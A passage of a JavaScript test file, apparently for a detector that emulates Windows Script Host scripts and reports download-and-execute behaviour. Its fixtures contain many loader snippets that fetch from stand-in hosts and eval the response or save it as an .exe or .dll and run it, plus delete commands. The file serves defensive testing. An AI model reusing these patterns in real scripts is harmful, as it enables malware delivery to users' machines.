    "var f = new ActiveXObject('Scripting.FileSystemObject').CreateTextFile('C:\\\\t\\\\log.txt'); f.Write('fetched ' + x.responseText.length); f.Close(); sh.Run('C:\\\\t\\\\log.txt');",
  ];
  for (const t of tails) {
    const { r, said } = run(XHR + SH + t);
    assert.deepEqual(said, [], t);
    assert.ok(!r.needs[0].usedBy.some(u => SE.runs(u)), t + ' ' + JSON.stringify(r.needs[0].usedBy));
  }
  // A decoder over its characters is its content.
  assert.equal(run(XHR + "var o = ''; var t = x.responseText; for (var i = 0; i < t.length; i++) o += String.fromCharCode(t.charCodeAt(i) ^ 5); eval(o);").said[0],
    'the answer to GET http://dl.example.invalid/next is decoded by this script and run as code (eval)');
});

// ── What is only possible ─────────────────────────────────────────────────

test('may: a flow behind a check not decided, after a place the script may have ended or left, through a function not known', () => {
  const cases = [
    ["if (WScript.Arguments.length < 0) eval(x.responseText);", 'the answer to GET http://dl.example.invalid/next may be run as code (eval)'],
    ["if (WScript.Arguments.length) WScript.Quit(); eval(x.responseText);", 'the answer to GET http://dl.example.invalid/next may be run as code (eval)'],
    ["if (WScript.Arguments.length) throw 1; eval(x.responseText);", 'the answer to GET http://dl.example.invalid/next may be run as code (eval)'],
    ["function f() { if (WScript.Arguments.length) return; eval(x.responseText); } f();", 'the answer to GET http://dl.example.invalid/next may be run as code (eval)'],
    ["eval(Codec.decode(x.responseText));", 'a value this script computes from the answer to GET http://dl.example.invalid/next may be run as code (eval)'],
    ["var a = []; a.push(x.responseText); a[WScript.Arguments.length] = 1; a[0] = 'calc.exe'; new ActiveXObject('WScript.Shell').Run(a[0]);",
      'a value this script computes from the answer to GET http://dl.example.invalid/next may be run as a command (WScript.Shell.Run)'],
    ["var c = WScript.Arguments.length ? x.responseText : 'calc'; eval(c);", 'the answer to GET http://dl.example.invalid/next may be run as code (eval)'],
    // (An item of an array written at a place not known may be another.)
    ["var a = []; a[WScript.Arguments.length] = x.responseText; eval(a[0]);", 'the answer to GET http://dl.example.invalid/next may be decoded by this script and run as code (eval)'],
  ];
  for (const [t, want] of cases) assert.deepEqual(run(XHR + t).said, [want], t);
  // (A `throw` a `catch` takes does not end it.)
  assert.equal(run(XHR + "try { if (WScript.Arguments.length) throw 1; } catch (e) {} eval(x.responseText);").said[0], 'the answer to GET http://dl.example.invalid/next is run as code (eval)');
});

test('depending on the answer: a flow behind conditions computed from that request\'s answer alone is said as followed', async () => {
  const A = 'the answer to GET http://dl.example.invalid/next ';
  const save = SAVE('C:\\\\t\\\\u.exe') + "new ActiveXObject('WScript.Shell').Run('C:\\\\t\\\\u.exe');";
  const dep = [A + 'is saved to C:\\t\\u.exe and run, depending on the answer (WScript.Shell.Run)'];
  const may = [A + 'may be saved to C:\\t\\u.exe and run (WScript.Shell.Run)'];
  for (const [t, want] of [
    // Its status, its state, its size, its content, whichever way the
    // check goes and whatever it compares with.
    ['if (x.status == 200) { ' + save + ' }', dep],
    ['if (x.status != 200) WScript.Quit(); ' + save, dep],
    ['if (x.readyState == 4 && x.status == 200) { ' + save + ' }', dep],
    ['if (x.responseText.length > 1000 && x.responseText.length < 99999) { ' + save + ' }', dep],
    ['if (x.responseText.length < 0) { ' + save + ' }', dep],
    ["if (x.responseText.indexOf('MZ') == 0) { " + save + ' }', dep],
    ["if (x.statusText == 'OK') { " + save + ' }', dep],
    ["var s0 = new ActiveXObject('ADODB.Stream'); s0.Open(); s0.Type = 1; s0.Write(x.responseBody); if (s0.Size > 10) { " + save + ' }', dep],
    ['function go() { if (x.status != 200) return; ' + save + ' } go();', dep],
    ['if (x.status == 200) { ' + SAVE('C:\\\\t\\\\u.exe') + " } new ActiveXObject('WScript.Shell').Run('C:\\\\t\\\\u.exe');", dep],
    ["var t = ''; if (x.status == 200) t = x.responseText; eval(t);", [A + 'is run as code, depending on the answer (eval)']],
    ["eval(x.responseText || 'WScript.Echo(1)');", [A + 'is run as code, depending on the answer (eval)']],
    ["eval(x.status == 200 ? x.responseText : '');", [A + 'is run as code, depending on the answer (eval)']],
    // Behind anything else: the environment, a file, the date, an
    // argument, a value not known, mixed in on either side.
    ["if (x.status == 200 && new ActiveXObject('Scripting.FileSystemObject').FileExists('C:\\\\a')) { " + save + ' }', may],
    ["if (new ActiveXObject('Scripting.FileSystemObject').FileExists('C:\\\\a') && x.status == 200) { " + save + ' }', may],
    ['if (x.status == WScript.Arguments.length) { ' + save + ' }', may],
    ['if (x.status + new Date().getDay() > 200) { ' + save + ' }', may],
    ['var ok = x.status; if (WScript.Arguments.length) ok = 0; if (ok == 200) { ' + save + ' }', may],
    ['if (x.status == 200) { if (WScript.Arguments.length) { ' + save + ' } }', may],
    ['function g() { if (x.status == 200) { if (WScript.Arguments.length) return; } ' + save + ' } g();', may],
    ['if (Codec.ok(x.responseText)) { ' + save + ' }', may],
    // Behind another request's answer.
    ["var y = new ActiveXObject('MSXML2.XMLHTTP'); y.open('GET', 'http://b.example.invalid/ok', false); y.send(); if (y.status == 200) { " + save + ' }', may],
    // Behind the same request sent again: which answer is not known.
    ["var a = x.responseText; x.open('GET', 'http://dl.example.invalid/next', false); x.send(); if (x.status == 200) eval(a);", [A + 'may be run as code (eval)']],
  ]) assert.deepEqual(run(XHR + t).said, want, t);
  // Rated as followed: high.
  const f = evalFinding(await scan(XHR + 'if (x.status == 200) eval(x.responseText);'));
  assert.equal(f.iocs.find(i => i.type === PATTERN).severity, 'high');
  assert.equal(f.severity, 'high');
});

test('a number computed from the answer only depends on it, whatever the operator; a string joined with + carries it', () => {
  for (const t of [
    "eval('WScript.Sleep(' + (parseInt(x.responseText, 10) + 1) + ')');",
    "var h = 0; for (var i = 0; i < x.responseText.length; i++) h += x.responseText.charCodeAt(i); eval('WScript.Echo(' + h + ')');",
    "new ActiveXObject('WScript.Shell').Run('C:\\\\t\\\\' + (x.responseText.charCodeAt(0) + 1) + '.exe');",
    "eval('WScript.Sleep(' + (parseInt(x.responseText, 10) * 1000) + ')');",
  ]) {
    const { r, said } = run(XHR + t);
    assert.deepEqual(said, [], t);
    assert.ok(!r.needs[0].usedBy.some(u => SE.runs(u)), t);
  }
  assert.equal(run(XHR + "eval('' + x.responseText + 1);").said.length, 1);
  assert.equal(run(XHR + "eval(x.responseText.substr(1) + 1);").said.length, 1);
});

test('a member read or written on null or undefined ends the script there, or the try it is in', () => {
  for (const t of ['var o = null; o.x = 1; eval(x.responseText);', 'var o; o.x; eval(x.responseText);', 'var o = null; o.f(); eval(x.responseText);', 'var o = {}; o.a.b = 1; eval(x.responseText);', 'var o = null; delete o.x; eval(x.responseText);']) {
    assert.deepEqual(run(XHR + t).said, [], t);
  }
  assert.equal(run(XHR + 'try { var o = null; o.x = 1; } catch (e) {} eval(x.responseText);').said.length, 1);
  assert.deepEqual(run(XHR + 'try { var o = null; o.x = 1; eval(x.responseText); } catch (e) {}').said, []);
  // In a branch not decided: only maybe.
  assert.deepEqual(run(XHR + 'var o = null; if (WScript.Arguments.length) o.x = 1; eval(x.responseText);').said, ['the answer to GET http://dl.example.invalid/next may be run as code (eval)']);
  // A value not known may be null: only maybe it throws, a write
  // through it too (the catch may run).
  assert.equal(run(XHR + 'WScript.Arguments(0).x = 1; eval(x.responseText);').said[0], 'the answer to GET http://dl.example.invalid/next is run as code (eval)');
  const t = run("var a = 's'; var o = WScript.Arguments.length ? {} : null; try { o.x = 1; a += 'b'; } catch (e) { a += 'c'; }\nWScript.Echo('R:' + a);").r.text;
  assert.ok(!t.includes("'R:sb'"), t);
  // `null[k]`, whatever `k`: it throws.
  assert.match(run("var a = 's'; var o = null; try { o[WScript.Arguments.length] = 1; a += 'b'; } catch (e) { a += 'K'; }\nWScript.Echo('R:' + a);").r.text, /WScript\.Echo\('R:sK'\)/);
});

test('finding: a flow that is only possible is a medium row with "may"; one on a path that runs, high', async () => {
  const f = evalFinding(await scan(XHR + 'if (WScript.Arguments.length > 0) eval(x.responseText);'));
  const row = f.iocs.find(i => i.type === PATTERN);
  assert.equal(row.severity, 'medium');
  assert.match(row.url, / may be run as code /);
  assert.equal(f.severity, 'medium');
});

// ── The files the script writes ───────────────────────────────────────────

test('files: they follow branches, deletes, moves, copies and a second write', () => {
  const head = XHR + SH + "var f = new ActiveXObject('Scripting.FileSystemObject'); function save(p) { " + SAVE("' + p + '").replace("'' + p + ''", 'p') + " }\n";
  const said = (t) => run(head + t).said;
  // Saved in one branch, run in the other: never both.
  assert.deepEqual(said("if (WScript.Arguments.length) save('C:\\\\t\\\\a.exe'); else sh.Run('C:\\\\t\\\\a.exe');"), []);
  // Two branches write it differently: one of the two, in either order.
  const other = "var t = f.CreateTextFile('C:\\\\t\\\\a.exe', true); t.Write('benign'); t.Close();";
  assert.deepEqual(said("if (WScript.Arguments.length) { " + other + " } else save('C:\\\\t\\\\a.exe'); sh.Run('C:\\\\t\\\\a.exe');"), ['the answer to GET http://dl.example.invalid/next may be saved to C:\\t\\a.exe and run (WScript.Shell.Run)']);
  assert.deepEqual(said("if (WScript.Arguments.length) save('C:\\\\t\\\\a.exe'); else { " + other + " } sh.Run('C:\\\\t\\\\a.exe');"), ['the answer to GET http://dl.example.invalid/next may be saved to C:\\t\\a.exe and run (WScript.Shell.Run)']);
  // Deleted, moved away, written over: what runs is not the answer.
  assert.deepEqual(said("save('C:\\\\t\\\\a.exe'); f.DeleteFile('C:\\\\t\\\\a.exe'); sh.Run('C:\\\\t\\\\a.exe');"), []);
  assert.deepEqual(said("save('C:\\\\t\\\\a.exe'); f.DeleteFile('C:\\\\t\\\\*.exe'); sh.Run('C:\\\\t\\\\a.exe');"), []);
  assert.deepEqual(said("save('C:\\\\t\\\\a.exe'); f.MoveFile('C:\\\\t\\\\a.exe', 'C:\\\\t\\\\b.txt'); sh.Run('C:\\\\t\\\\a.exe');"), []);
  assert.deepEqual(said("save('C:\\\\t\\\\a.exe'); " + other + " sh.Run('C:\\\\t\\\\a.exe');"), []);
  // Moved to where it is run, into a folder, copied: it is there.
  assert.equal(said("save('C:\\\\t\\\\a.tmp'); f.MoveFile('C:\\\\t\\\\a.tmp', 'C:\\\\t\\\\a.exe'); sh.Run('C:\\\\t\\\\a.exe');").length, 1);
  assert.equal(said("save('C:\\\\t\\\\a.exe'); f.CopyFile('C:\\\\t\\\\a.exe', 'C:\\\\u\\\\'); sh.Run('C:\\\\u\\\\a.exe');").length, 1);
  // A path as Windows reads it.
  assert.equal(said("save('C:\\\\t\\\\a.exe'); sh.Run('c:/T/./x/../A.EXE');").length, 1);
});

test('files: once the script has started another program, what a file written before holds is only possible', () => {
  const head = XHR + SH + SAVE('C:\\\\t\\\\a.exe');
  const said = (t) => run(head + t).said;
  const A = 'the answer to GET http://dl.example.invalid/next ';
  const may = [A + 'may be saved to C:\\t\\a.exe and run (WScript.Shell.Run)'];
  // Whatever the program, whether or not the script waits for it: what
  // it does to the file is not read (cmd.exe's del, rd, an echo into it,
  // Remove-Item, xcopy).
  for (const cmd of ['cmd /c del /q C:\\\\t\\\\a.exe', 'cmd /c del "C:\\\\t\\\\a.exe"', 'cmd /c rd /s /q C:\\\\t', 'cmd /c echo x> C:\\\\t\\\\a.exe', 'powershell Remove-Item C:\\\\t\\\\a.exe', 'xcopy /y C:\\\\u\\\\a.exe C:\\\\t\\\\', 'notepad.exe']) {
    for (const wait of [', 0, true', '']) {
      const got = said("sh.Run('" + cmd + "'" + wait + "); sh.Run('C:\\\\t\\\\a.exe');");
      assert.deepEqual(got.slice(-1), may, cmd + wait);
    }
  }
  // A COM call the model does not follow, and one on what it gave (a
  // WMI delete, an archive unpacked over the folder): the same.
  assert.deepEqual(said("GetObject('winmgmts:').Get(\"CIM_DataFile.Name='C:\\\\\\\\t\\\\\\\\a.exe'\").Delete(); sh.Run('C:\\\\t\\\\a.exe');"), may);
  assert.deepEqual(said("new ActiveXObject('Shell.Application').NameSpace('C:\\\\t').CopyHere('C:\\\\u\\\\z.zip'); sh.Run('C:\\\\t\\\\a.exe');"), may);
  // A call the model follows that reaches no file, or one not followed
  // of an object none of whose calls reaches a file: as written.
  assert.deepEqual(said("WScript.Sleep(100); sh.Run('C:\\\\t\\\\a.exe');"), [A + 'is saved to C:\\t\\a.exe and run (WScript.Shell.Run)']);
  assert.deepEqual(said("x.foo(); WScript.Bar(); sh.Run('C:\\\\t\\\\a.exe');"), [A + 'is saved to C:\\t\\a.exe and run (WScript.Shell.Run)']);
  // Exec, ShellExecute and WMI start one too.
  assert.deepEqual(said("sh.Exec('calc.exe'); sh.Run('C:\\\\t\\\\a.exe');"), may);
  assert.deepEqual(said("new ActiveXObject('Shell.Application').ShellExecute('calc.exe'); sh.Run('C:\\\\t\\\\a.exe');"), may);
  // Written after it: as written.
  assert.deepEqual(run(XHR + SH + "sh.Run('calc.exe');" + SAVE('C:\\\\t\\\\a.exe') + "sh.Run('C:\\\\t\\\\a.exe');").said, [A + 'is saved to C:\\t\\a.exe and run (WScript.Shell.Run)']);
  // cmd.exe's ren, move and copy are not read: the file they would make is not one the script wrote.
  assert.deepEqual(run(XHR + SH + SAVE('C:\\\\t\\\\a.tmp') + "sh.Run('cmd /c ren C:\\\\t\\\\a.tmp a.exe', 0, true); sh.Run('C:\\\\t\\\\a.exe');").said,
    [A + 'is saved to C:\\t\\a.tmp; the script then starts cmd with a command line that names it: cmd /c ren C:\\t\\a.tmp a.exe (WScript.Shell.Run)']);
  // A file read back after one: only maybe what was written.
  const { r } = run(XHR + SH + SAVE('C:\\\\t\\\\a.js') + "sh.Run('calc.exe', 0, true); var q = new ActiveXObject('ADODB.Stream'); q.Open(); q.Type = 1; q.LoadFromFile('C:\\\\t\\\\a.js'); q.SaveToFile('C:\\\\t\\\\b.exe', 2); sh.Run('C:\\\\t\\\\b.exe');");
  assert.deepEqual(plain(SE.statements(r).map(x => x.text)), [A + 'may be saved to C:\\t\\b.exe and run (WScript.Shell.Run)']);
});

test('files: paths as Windows compares them: names upper-cased unit by unit, `..` not resolved above where a relative path starts', () => {
  const head = XHR + SH;
  const said = (p, q) => run(head + SAVE(p) + "sh.Run('" + q + "');").said.length;
  assert.equal(said('..\\\\a.exe', 'a.exe'), 0);
  assert.equal(said('x\\\\..\\\\..\\\\a.exe', 'a.exe'), 0);
  assert.equal(said('..\\\\a.exe', '..\\\\A.EXE'), 1);
  assert.equal(said('x\\\\..\\\\a.exe', 'a.exe'), 1);
  assert.equal(said('C:\\\\..\\\\a.exe', 'c:\\\\a.exe'), 1);
  // (Above a part not known: not resolved either.)
  assert.equal(run(head + "var d = sh.ExpandEnvironmentStrings('%TEMP%');" + SAVE("' + d + '\\\\..\\\\a.exe").replace("'' + d + ''", 'd') + "sh.Run('a.exe');").said.length, 0);
  // The Kelvin sign and the Ohm sign are not K and omega; ß is not SS; é is É.
  assert.equal(said('C:\\\\t\\\\\\u212a.exe', 'C:\\\\t\\\\k.exe'), 0);
  assert.equal(said('C:\\\\t\\\\\\u2126.exe', 'C:\\\\t\\\\\\u03c9.exe'), 0);
  assert.equal(said('C:\\\\t\\\\\\u00df.exe', 'C:\\\\t\\\\SS.exe'), 0);
  assert.equal(said('C:\\\\t\\\\\\u00e9.exe', 'C:\\\\t\\\\\\u00c9.EXE'), 1);
  assert.equal(SE.upcase('a\u00dfk\u212a\u00e9'), 'A\u00dfK\u212a\u00c9');
});

test('files: a rename by Name, a folder deleted, moved or copied, and a path that cannot be told apart from a file\'s', () => {
  const head = XHR + SH + "var f = new ActiveXObject('Scripting.FileSystemObject');\n" + SAVE('C:\\\\t\\\\a.exe');
  const said = (t) => run(head + t).said;
  const A = 'the answer to GET http://dl.example.invalid/next ';
  assert.deepEqual(said("f.GetFile('C:\\\\t\\\\a.exe').Name = 'b.txt'; sh.Run('C:\\\\t\\\\a.exe');"), []);
  assert.deepEqual(said("var g = f.GetFile('C:\\\\t\\\\a.exe'); g.Name = 'b.exe'; sh.Run('C:\\\\t\\\\b.exe');"), [A + 'is saved to C:\\t\\b.exe and run (WScript.Shell.Run)']);
  for (const t of ["f.DeleteFolder('C:\\\\T');", "f.DeleteFolder('C:\\\\*');", "f.GetFolder('C:\\\\t').Delete();", "f.MoveFolder('C:\\\\t', 'C:\\\\u');", "f.GetFolder('C:\\\\t').Name = 'v';"]) {
    assert.deepEqual(said(t + " sh.Run('C:\\\\t\\\\a.exe');"), [], t);
  }
  assert.deepEqual(said("f.MoveFolder('C:\\\\t', 'C:\\\\u\\\\'); sh.Run('C:\\\\u\\\\t\\\\a.exe');"), [A + 'is saved to C:\\u\\t\\a.exe and run (WScript.Shell.Run)']);
  assert.deepEqual(said("f.CopyFolder('C:\\\\t', 'C:\\\\u'); sh.Run('C:\\\\u\\\\a.exe');"), [A + 'is saved to C:\\u\\a.exe and run (WScript.Shell.Run)']);
  // Deleted or written by a path not known: the file may be gone, or
  // another; by a path whose name differs, it is not that file.
  const may = [A + 'may be saved to C:\\t\\a.exe and run (WScript.Shell.Run)'];
  assert.deepEqual(said("f.DeleteFile(WScript.Arguments(0)); sh.Run('C:\\\\t\\\\a.exe');"), may);
  assert.deepEqual(said("f.DeleteFile('C:\\\\t\\\\' + WScript.Arguments(0)); sh.Run('C:\\\\t\\\\a.exe');"), may);
  assert.deepEqual(said("var t = f.CreateTextFile(WScript.Arguments(0), true); t.Write('x'); t.Close(); sh.Run('C:\\\\t\\\\a.exe');"), may);
  assert.deepEqual(said("f.DeleteFile(sh.ExpandEnvironmentStrings('%TEMP%') + '\\\\b.exe'); sh.Run('C:\\\\t\\\\a.exe');"), [A + 'is saved to C:\\t\\a.exe and run (WScript.Shell.Run)']);
});

// ── Host objects as their documentation has them ─────────────────────────

test('ADODB.Stream: a write at a place overwrites, a read reads from the place and as much as asked, SetEOS ends it, Close empties it', () => {
  const st = "var s = new ActiveXObject('ADODB.Stream'); s.Open(); s.Type = 2; s.Charset = 'us-ascii';\n";
  const layer = (t) => { const r = run(st + t).r; return r.layers.map(l => l.text || l.code); };
  assert.deepEqual(layer("s.WriteText('WScript.Echo(1111);'); s.Position = 0; s.WriteText('WScript.Echo(2);//'); s.Position = 0; eval(s.ReadText());"), ['WScript.Echo(2);//;']);
  assert.deepEqual(layer("s.WriteText('var marker = 1;'); eval(s.ReadText());"), ['']);
  assert.deepEqual(layer("s.WriteText('WScript.Echo(1);WScript.Echo(2);'); s.Position = 0; eval(s.ReadText(15));"), ['WScript.Echo(1)']);
  assert.deepEqual(layer("s.WriteText('WScript.Echo(1);WScript.Echo(2);'); s.Position = 16; s.SetEOS(); s.Position = 0; eval(s.ReadText());"), ['WScript.Echo(1);']);
  assert.deepEqual(layer("s.WriteText('WScript.Echo(1);'); s.Close(); s.Open(); s.Type = 2; s.Charset = 'us-ascii'; s.WriteText('WScript.Echo(2);'); s.Position = 0; eval(s.ReadText());"), ['WScript.Echo(2);']);
});

test('ADODB.Stream: an answer cut off before it is saved is not saved; the wrong kind of data, or Open twice, throws', () => {
  assert.deepEqual(run(XHR + "var s = new ActiveXObject('ADODB.Stream'); s.Open(); s.Type = 1; s.Write(x.responseBody); s.Position = 0; s.SetEOS(); s.SaveToFile('C:\\\\t\\\\a.exe', 2);" + SH + "sh.Run('C:\\\\t\\\\a.exe');").said, []);
  // Write on a text stream (the default Type) throws: nothing is saved.
  assert.deepEqual(run(XHR + "var s = new ActiveXObject('ADODB.Stream'); s.Open(); try { s.Write(x.responseBody); s.SaveToFile('C:\\\\t\\\\a.exe', 2); } catch (e) {}" + SH + "sh.Run('C:\\\\t\\\\a.exe');").said, []);
  assert.deepEqual(run(XHR + "var s = new ActiveXObject('ADODB.Stream'); s.Type = 1; s.Open(); try { s.Open(); s.Write(x.responseBody); s.SaveToFile('C:\\\\t\\\\a.exe', 2); } catch (e) {}" + SH + "sh.Run('C:\\\\t\\\\a.exe');").said, []);
  // CopyTo from the end of what a stream holds copies nothing.
  assert.deepEqual(run(XHR + "var s = new ActiveXObject('ADODB.Stream'); s.Open(); s.Type = 1; s.Write(x.responseBody); var d = new ActiveXObject('ADODB.Stream'); d.Open(); d.Type = 1; s.CopyTo(d); d.SaveToFile('C:\\\\t\\\\a.exe', 2);" + SH + "sh.Run('C:\\\\t\\\\a.exe');").said, []);
  // Without 2, a file there already is not written over.
  const own = "var t = new ActiveXObject('Scripting.FileSystemObject').CreateTextFile('C:\\\\t\\\\a.cmd', true); t.Write('echo hi'); t.Close();\n";
  assert.deepEqual(run(XHR + own + "var s = new ActiveXObject('ADODB.Stream'); s.Open(); s.Type = 1; s.Write(x.responseBody); try { s.SaveToFile('C:\\\\t\\\\a.cmd'); } catch (e) {}" + SH + "sh.Run('C:\\\\t\\\\a.cmd');").said, []);
});

test('requests: an asynchronous one is not answered at send; a wait for it is; WinHttp has no onreadystatechange; abort leaves no answer', () => {
  const asy = "var x = new ActiveXObject('MSXML2.XMLHTTP'); x.open('GET', 'http://a.example.invalid/x', true);";
  assert.deepEqual(run(asy + " x.send(); eval(x.responseText);").said, []);
  assert.deepEqual(run(asy + " x.onreadystatechange = function () { if (x.readyState == 4) eval(x.responseText); }; x.send(); WScript.Quit();").said, []);
  assert.deepEqual(run(asy + " x.send(); while (x.readyState != 4) WScript.Sleep(100); eval(x.responseText);").said, ['the answer to GET http://a.example.invalid/x is run as code (eval)']);
  assert.deepEqual(run(asy + " x.send(); WScript.Sleep(5000); eval(x.responseText);").said, ['the answer to GET http://a.example.invalid/x may be run as code (eval)']);
  assert.deepEqual(run("var w = new ActiveXObject('WinHttp.WinHttpRequest.5.1'); w.Open('GET', 'http://a.example.invalid/x', false); w.onreadystatechange = function () { eval(w.ResponseText); }; w.Send();").said, []);
  assert.deepEqual(run(XHR + "x.abort(); eval(x.responseText);").said, []);
  // ServerXMLHTTP, as WinHttp, opens synchronous unless told; whether a
  // request is asynchronous not known, its answer may be there.
  assert.deepEqual(run("var x = new ActiveXObject('MSXML2.ServerXMLHTTP.6.0'); x.open('GET', 'http://a.example.invalid/x'); x.send(); eval(x.responseText);").said, ['the answer to GET http://a.example.invalid/x is run as code (eval)']);
  assert.deepEqual(run("var x = new ActiveXObject('MSXML2.XMLHTTP'); x.open('GET', 'http://a.example.invalid/x'); x.send(); eval(x.responseText);").said, []);
  assert.deepEqual(run("var x = new ActiveXObject('MSXML2.XMLHTTP'); x.open('GET', 'http://a.example.invalid/x', WScript.Arguments.length > 0); x.send(); eval(x.responseText);").said, ['the answer to GET http://a.example.invalid/x may be run as code (eval)']);
});

test('WScript.Quit ends the script inside a try too', () => {
  const { r, said } = run("try { WScript.Quit(); } catch (e) {}\n" + XHR + 'eval(x.responseText);');
  assert.equal(r.effects.length, 0);
  assert.deepEqual(said, []);
});

// ── Caps ──────────────────────────────────────────────────────────────────

test('caps: a cheap call of one kind does not spend what a request needs; past a cap a flow is still said, and the cut is', async () => {
  const tail = XHR + 'eval(x.responseText);';
  const fso = "var f = new ActiveXObject('Scripting.FileSystemObject');";
  for (const head of [fso + ' for (var i = 0; i < 1100; i++) f.GetTempName();', fso + " for (var i = 0; i < 1100; i++) f.GetFile('C:\\\\t\\\\' + i).Path;",
    "var sh = new ActiveXObject('WScript.Shell'); for (var i = 0; i < 70; i++) sh.ExpandEnvironmentStrings('%V' + i + '%');",
    "var sh = new ActiveXObject('WScript.Shell'); for (var i = 0; i < 130; i++) sh.RegWrite('HKCU\\\\Software\\\\K\\\\v' + i, 'x');"]) {
    assert.deepEqual(run(head + '\n' + tail).said, ['the answer to GET http://dl.example.invalid/next is run as code (eval)'], head);
  }
  const reqs = "var y = new ActiveXObject('MSXML2.XMLHTTP'); for (var i = 0; i < 70; i++) { y.open('GET', 'http://c' + i + '.example.invalid/', false); y.send(); }\n";
  assert.deepEqual(run(reqs + tail).said, ['an answer that is not listed is run as code (eval)']);
  const files = fso + " for (var i = 0; i < 260; i++) { var t = f.CreateTextFile('C:\\\\t\\\\d' + i + '.txt', true); t.Close(); }\n";
  assert.deepEqual(run(files + XHR + SAVE('C:\\\\t\\\\a.exe') + SH + "sh.Run('C:\\\\t\\\\a.exe');").said, ['the answer to GET http://dl.example.invalid/next is saved to C:\\t\\a.exe and run (WScript.Shell.Run)']);
  // The cut is a part not read, and a fact.
  const all = await scan(reqs + tail);
  assert.ok(all.some(x => x && x._incomplete && /listed only part/.test(x._incomplete.what)));
  const b = all.find(x => x && x.encoding === 'script-behaviour')._behaviour;
  assert.match(b.evaluation.cut, /answers needed, not listed one by one/);
  // A value made of more places than are followed keeps the answer.
  for (const v of ["sh.ExpandEnvironmentStrings('%V' + i + '%')", "sh.RegRead('HKCU\\\\K\\\\v' + i)"]) {
    assert.deepEqual(run(XHR + SH + 'var v = ""; for (var i = 0; i < 12; i++) v += ' + v + '; eval(v + x.responseText);').said, ['the answer to GET http://dl.example.invalid/next is run as code (eval)'], v);
  }
  // Statements past their cap are counted in the cut.
  const five = "var a = ['a', 'b', 'c', 'd', 'e', 'f']; for (var i = 0; i < 6; i++) { var y = new ActiveXObject('MSXML2.XMLHTTP'); y.open('GET', 'http://' + a[i] + '.example.invalid/', false); y.send(); eval(y.responseText); }";
  const b5 = (await scan(five)).find(x => x && x.encoding === 'script-behaviour')._behaviour;
  assert.equal(b5.statements.length, 4);
  assert.match(b5.evaluation.cut, /2 download-and-run statements not listed/);
});

test('caps: one call made again and again does not use up the room the texts have', () => {
  const v = 'v'.repeat(2000);
  const src = "var sh = new ActiveXObject('WScript.Shell'); for (var i = 0; i < 200; i++) sh.RegWrite('HKCU\\\\Software\\\\K\\\\x', '" + v + "');\n"
    + "var x = new ActiveXObject('MSXML2.XMLHTTP'); x.open('GET', 'http://dl.example.invalid/" + 'a'.repeat(200) + "/stage2.bin', false); x.send(); eval(x.responseText);";
  assert.match(run(src).said[0], /\/stage2\.bin is run as code/);
});

// ── Memory ────────────────────────────────────────────────────────────────

test('memory: what the files hold is charged to the budget, kept up to a cap, and no write copies what was written before', () => {
  const big = "var c = '0123456789abcdef'; while (c.length < 65536) c += c;\n";
  const src = big + "var f = new ActiveXObject('Scripting.FileSystemObject'); for (var i = 0; i < 200; i++) { var t = f.CreateTextFile('C:\\\\t\\\\f' + i + '.txt', true); t.Write(c); t.Close(); }";
  const { r, b } = run(src);
  assert.ok(b.mem >= 4 * 1024 * 1024, String(b.mem));
  assert.ok(r.worldMore.fileText > 0, JSON.stringify(r.worldMore));
  // Many small writes to one file: steps, not time, bound them.
  const t0 = Date.now();
  const tiny = run("var f = new ActiveXObject('Scripting.FileSystemObject').CreateTextFile('C:\\\\t\\\\g.txt', true); for (var i = 0; i < 100000; i++) f.Write('a'); f.Close(); var t = new ActiveXObject('Scripting.FileSystemObject').OpenTextFile('C:\\\\t\\\\g.txt').ReadAll(); eval('var n = ' + t.length);");
  assert.ok(Date.now() - t0 < 3000);
  assert.equal(tiny.r.stopped, null);
  assert.deepEqual(tiny.r.layers.map(l => l.text || l.code), ['var n = 100000']);
});

// ── Forms of names ────────────────────────────────────────────────────────

test('names: a versioned ProgID, eval as a value (`(0, eval)`, `this["eval"]`)', () => {
  assert.equal(run(XHR + "new ActiveXObject('WScript.Shell.1').Run(x.responseText);").said[0], 'the answer to GET http://dl.example.invalid/next is run as a command (WScript.Shell.Run)');
  assert.equal(run("var x = new ActiveXObject('MSXML2.XMLHTTP.6.0'); x.open('GET', 'http://dl.example.invalid/next', false); x.send(); eval(x.responseText);").said.length, 1);
  assert.equal(run(XHR + '(0, eval)(x.responseText);').said[0], 'the answer to GET http://dl.example.invalid/next is run as code (eval)');
  assert.equal(run(XHR + 'this["eval"](x.responseText);').said[0], 'the answer to GET http://dl.example.invalid/next is run as code (eval)');
  assert.deepEqual(run('var r = (0, eval)("1 + 1"); var t = typeof eval;').r.layers.map(l => l.text || l.code), ['1 + 1']);
});

test('a program that is one of a few paths is shown as it is known; the file it is handed is named', () => {
  const src = XHR + SAVE('C:\\\\t\\\\a.dll') + SH
    + "var f = new ActiveXObject('Scripting.FileSystemObject'); var p = WScript.Arguments.length ? sh.ExpandEnvironmentStrings('%SystemRoot%\\\\SysWOW64\\\\rundll32.exe') : sh.ExpandEnvironmentStrings('%SystemRoot%\\\\system32\\\\rundll32.exe');\n"
    + "sh.Run(p + ' ' + f.GetFile('C:\\\\t\\\\a.dll').ShortPath + ',Start');";
  const said = run(src).said;
  assert.equal(said.length, 1);
  assert.match(said[0], /^the answer to GET http:\/\/dl\.example\.invalid\/next is saved to C:\\t\\a\.dll; the script then starts .* with a command line that names it: /);
});

test('hostile: long command lines, wildcards and versioned names take time in proportion', () => {
  const t0 = Date.now();
  // A long command line naming many files kept: each file looked at is
  // a step, the line's length work.
  const many0 = XHR + "var f = new ActiveXObject('Scripting.FileSystemObject'); var s = new ActiveXObject('ADODB.Stream'); s.Open(); s.Type = 1; s.Write(x.responseBody);"
    + " for (var i = 0; i < 250; i++) s.SaveToFile('C:\\\\t\\\\' + new Array(60).join('a') + i, 2); var l = 'cmd /c ' + new Array(4000).join('\"a\" & b | ');"
    + " for (var j = 0; j < 20000; j++) new ActiveXObject('WScript.Shell').Run(l);";
  const big = run(many0);
  assert.ok(big.r.stopped === null || /budget/.test(String(big.r.stopped)), String(big.r.stopped));
  // A wildcard of stars against long names.
  const many = "var f = new ActiveXObject('Scripting.FileSystemObject'); var n = new Array(500).join('a'); for (var i = 0; i < 200; i++) { var t = f.CreateTextFile('C:\\\\t\\\\' + n + i, true); t.Close(); } f.DeleteFile('C:\\\\t\\\\' + new Array(200).join('*a') + 'b');";
  const { r } = run(many);
  assert.ok(r.effects.length > 0);
  // Deletes and writes at paths not known, with many files kept: each
  // file looked at is a step, and the steps stop it.
  const vague = run("var f = new ActiveXObject('Scripting.FileSystemObject'); var s = new ActiveXObject('ADODB.Stream'); s.Open(); s.Type = 1; s.Write(WScript.Arguments(0));"
